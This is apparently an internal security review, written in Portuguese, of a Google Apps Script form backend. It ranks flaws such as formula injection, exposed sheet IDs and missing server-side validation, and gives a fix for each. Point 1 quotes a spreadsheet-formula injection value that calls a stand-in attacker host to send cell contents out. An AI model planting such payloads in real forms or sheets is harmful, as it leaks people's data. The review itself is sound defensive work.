# Script da Climiana: o que está mal, comparado com o do site da Anabela

Para corrigir a seguir. Nada foi alterado na pasta da Climiana: esta lista vem só de ler `docs/apps-script-orcamento.gs`, `client/src/pages/Orcamento.tsx`, `client/src/lib/origem.ts` e `.github/workflows/deploy.yml`.

Cada ponto diz o que se passa na Climiana, porque importa, e como está feito no script da Anabela (`apps-script/Codigo.gs`, testado em `apps-script/testes/simulador.test.js`). Ordenado por gravidade.

## Graves

### 1. Injeção de fórmulas na folha
- **Climiana:** `sheet.appendRow([... payload.nomeCompleto ...])` grava o que vier. Um pedido com nome `=IMPORTXML("http://atacante.example/"&A1;"//a")` (ou `=HYPERLINK(...)`) é interpretado pela folha como fórmula, e pode enviar o conteúdo de células para fora ou enganar quem abre a folha.
- **Anabela:** as células são escritas com formato texto (`@`) e, se começarem por `= + - @` (ou tab, enter), levam uma plica à frente. Testado com 7 variantes.
- **Corrigir:** aplicar `setNumberFormat('@')` e a função `protegerCelula` a todos os campos de texto.

### 2. O ID da folha e o email estão num repositório público
- **Climiana:** `SPREADSHEET_ID = "1dKbH..."` e `climiana@gmail.com` estão escritos no código. O repositório `githugotorres/Climiana` é **público**, e o ID aparece em três ficheiros (`docs/apps-script-orcamento.gs`, `docs/orcamento-google-sheets.md`, `_backup/pixel-2026-11-03/orcamento-google-sheets.md`). O ID não dá acesso por si, mas diz a quem quer atacar onde está a folha. Se a folha alguma vez ficar com a partilha larga ("qualquer pessoa com o link"), fica logo exposta.
- **Anabela:** o script está ligado à folha (`getActiveSpreadsheet`) e não tem ID. Um teste procura IDs, URLs de Web App e chaves em todos os ficheiros do repositório.
- **Corrigir:** usar o script ligado à folha; tirar o ID dos três ficheiros (mas ficam no histórico do Git: ver ponto 3).

### 3. Confirmar quem vê a folha
- **Climiana:** os documentos não dizem com quem a folha está partilhada nem exigem "Acesso geral: Restrito". Com o ID público, convém confirmar já.
- **Anabela:** o guia obriga a partilha só com duas pessoas, "Restrito", e tem uma lista de verificação (janela anónima).
- **Corrigir:** abrir a folha da Climiana numa janela anónima. Se abrir, restringir de imediato. Considerar que o ID antigo ficou exposto no histórico do Git: se houver dúvida, criar uma folha nova e deixar de usar a antiga.

### 4. Sem validação no servidor
- **Climiana:** `doPost` não valida nada. A validação (`canSubmit`, regex do email) existe só no browser, e quem envia diretamente para o URL `/exec` (com `curl`, por exemplo) salta tudo. Aceita campos vazios, emails inválidos, textos de qualquer tamanho.
- **Anabela:** todos os campos validados no servidor: tamanho máximo (recusa em vez de cortar), formato de email e telemóvel, valores só das listas permitidas, consentimento obrigatório.
- **Corrigir:** copiar `ler()` e `MAXIMOS`/listas do `Codigo.gs`, adaptando os campos.

### 5. Sem limite de envios: pode encher a folha e esgotar os emails
- **Climiana:** qualquer pessoa pode enviar milhares de pedidos. Cada um grava uma linha e envia um email com `MailApp`, que tem um limite diário (cerca de 100 em contas Gmail gratuitas, como diz o próprio guia). Depois de esgotado, os pedidos legítimos deixam de gerar email, sem aviso.
- **Anabela:** máximo de 6 pedidos por minuto no total e 2 por minuto do mesmo email (CacheService + LockService). Testado.
- **Corrigir:** copiar `excedeLimite()` e o bloqueio à volta da gravação.

### 6. Honeypot só no browser
- **Climiana:** o `website` é verificado em `Orcamento.tsx`, mas o script não o lê. Um robô que envie direto para o URL passa. O browser também nunca envia o campo (retorna antes do `fetch`), por isso o script nem o recebe.
- **Anabela:** o servidor verifica o honeypot e responde "ok" sem guardar nem enviar nada. Testado.
- **Corrigir:** verificar `p.website` no início do `doPost`.

## Médias

### 7. O email leva todos os dados do pedido
- **Climiana:** o email inclui nome, email, telemóvel, morada e descrição. Os dados pessoais ficam duplicados na caixa de correio, fora do controlo da folha, e o nome vai no assunto.
- **Anabela:** o email só tem o nome, o tipo de contacto e uma ligação para a folha; o assunto do email é fixo.
- **Corrigir:** decidir se a Climiana precisa do conteúdo por email (pode ser um requisito do negócio). Se sim, pelo menos tirar o nome do assunto.

### 8. Resposta de erro devolve a mensagem interna
- **Climiana:** `catch (error) { ... error: String(error) }` devolve ao exterior o texto do erro do Apps Script (pode mostrar nomes de folhas, linhas do código, permissões).
- **Anabela:** só devolve códigos fixos (`validacao`, `limite`, `gravacao`, `ocupado`); o pormenor vai para `Logger.log`.
- **Corrigir:** devolver `{ok:false, error:'gravacao'}` e registar o resto.

### 9. Campo "Origem" controlado por quem visita
- **Climiana:** `origem.ts` guarda qualquer valor de `?origem=` ou `?utm_campaign=` (cortado a 80 caracteres) e o script grava-o sem filtro. Qualquer pessoa pode escrever o que quiser nessa coluna (incluindo fórmulas, ver ponto 1).
- **Anabela:** só aceita origens de uma lista fixa.
- **Corrigir:** lista de origens conhecidas, ou pelo menos limpar para letras, números e hífens.

### 10. Campos de lista aceitam qualquer valor
- **Climiana:** `tipoServico`, `tipoEspaco`, `urgencia`, `novaOuSubstituicao`, `temProjetoInstalacao` são gravados como chegam.
- **Anabela:** valores fora das listas são rejeitados.
- **Corrigir:** listas permitidas no servidor.

### 11. Caminho alternativo que aceita JSON arbitrário
- **Climiana:** `e.parameter ... : JSON.parse(e.postData.contents)` aceita um segundo formato de corpo, sem necessidade (o site só envia form-urlencoded) e sem validação.
- **Anabela:** só `e.parameter`.
- **Corrigir:** remover o ramo JSON.

## Baixas

### 12. Sem estado do pedido
- **Climiana:** a folha não tem coluna de acompanhamento. **Anabela:** coluna "Estado" com lista (Novo, Contactado, Reunião marcada, Cliente, Fechado). **Corrigir:** acrescentar (útil para um CRM).

### 13. O código está copiado em vários sítios
- **Climiana:** o mesmo script está em `docs/apps-script-orcamento.gs`, dentro do `docs/orcamento-google-sheets.md` e dentro de `_backup/...`. Corrigir um e esquecer os outros deixa o código inseguro à vista. **Anabela:** uma só cópia (`Codigo.gs`); o guia só aponta para ela.

### 14. Sem `doGet`
- **Climiana:** abrir o URL no browser mostra a página de erro do Google. **Anabela:** devolve um JSON sem dados. Só cosmético.

### 15. Sem coluna de consentimento
- **Climiana:** o consentimento RGPD é pedido no site, mas não fica registado na folha. **Anabela:** coluna "Consentimento". **Corrigir:** acrescentar, com data e hora (já existe na primeira coluna).

### 16. Sem testes do servidor
- **Climiana:** só há o teste manual de email. **Anabela:** 92 testes automáticos (`node apps-script/testes/simulador.test.js`), incluindo ataques. **Corrigir:** adaptar o simulador ao script da Climiana. Os mesmos testes falham no script atual, que é exatamente o que se quer ver antes de corrigir.

### 17. Nota sobre o "segredo" no GitHub Actions
- **Climiana:** `VITE_ORCAMENTO_WEBHOOK_URL` está como secret do GitHub Actions, mas acaba dentro do JavaScript publicado, por isso é visível a quem abre o site. Não é um problema (é assim que tem de ser), mas não protege nada. A proteção real tem de estar no script, que é o que os pontos acima corrigem.

## Ordem sugerida

1. Pontos 3 e 2: ver quem vê a folha e tirar o ID do código (10 minutos).
2. Pontos 1, 4, 5, 6: copiar do `Codigo.gs` da Anabela (validação, fórmulas, limite, honeypot).
3. Pontos 7 a 11 conforme o que o negócio precisar.
4. Pontos 12 a 17: melhorias.
